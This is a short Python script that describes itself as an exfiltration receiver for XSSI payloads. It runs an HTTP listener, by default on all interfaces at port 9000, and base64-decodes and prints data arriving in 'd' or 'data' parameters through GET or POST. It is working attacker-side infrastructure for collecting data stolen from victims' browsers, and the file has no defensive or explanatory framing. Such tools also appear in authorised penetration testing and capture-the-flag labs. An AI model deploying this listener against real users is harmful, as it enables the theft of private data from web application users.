#!/usr/bin/env python3
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlparse, parse_qs
import argparse
import base64
import json


def decode_payload(value):
    if value is None:
        return None
    padded = value + "==="
    try:
        raw = base64.b64decode(padded)
    except Exception:
        try:
            raw = base64.urlsafe_b64decode(padded)
        except Exception:
            return value
    return raw.decode("utf-8", errors="replace")


class Handler(BaseHTTPRequestHandler):
    def _handle_payload(self, source, params):
        print(f"\n--- request ({source}) ---", flush=True)
        value = params.get("d", [None])[0]
        if value is None:
            value = params.get("data", [None])[0]
        text = decode_payload(value)
        if text is None:
            print(f"no payload key found; params={params}", flush=True)
            return
        print(text, flush=True)
        try:
            print(json.loads(text), flush=True)
        except Exception:
            pass

    def do_GET(self):
        query = parse_qs(urlparse(self.path).query)
        self._handle_payload(f"GET {self.path}", query)
        self.send_response(204)
        self.end_headers()

    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length).decode("utf-8", errors="replace")
        form = parse_qs(body)
        self._handle_payload(f"POST {self.path}", form)
        self.send_response(204)
        self.end_headers()

    def log_message(self, *args):
        return


def main():
    parser = argparse.ArgumentParser(description="Simple exfil receiver for XSSI payloads.")
    parser.add_argument("--host", default="0.0.0.0")
    parser.add_argument("--port", type=int, default=9000)
    args = parser.parse_args()
    server = HTTPServer((args.host, args.port), Handler)
    print(f"listening on http://{args.host}:{args.port}", flush=True)
    server.serve_forever()


if __name__ == "__main__":
    main()
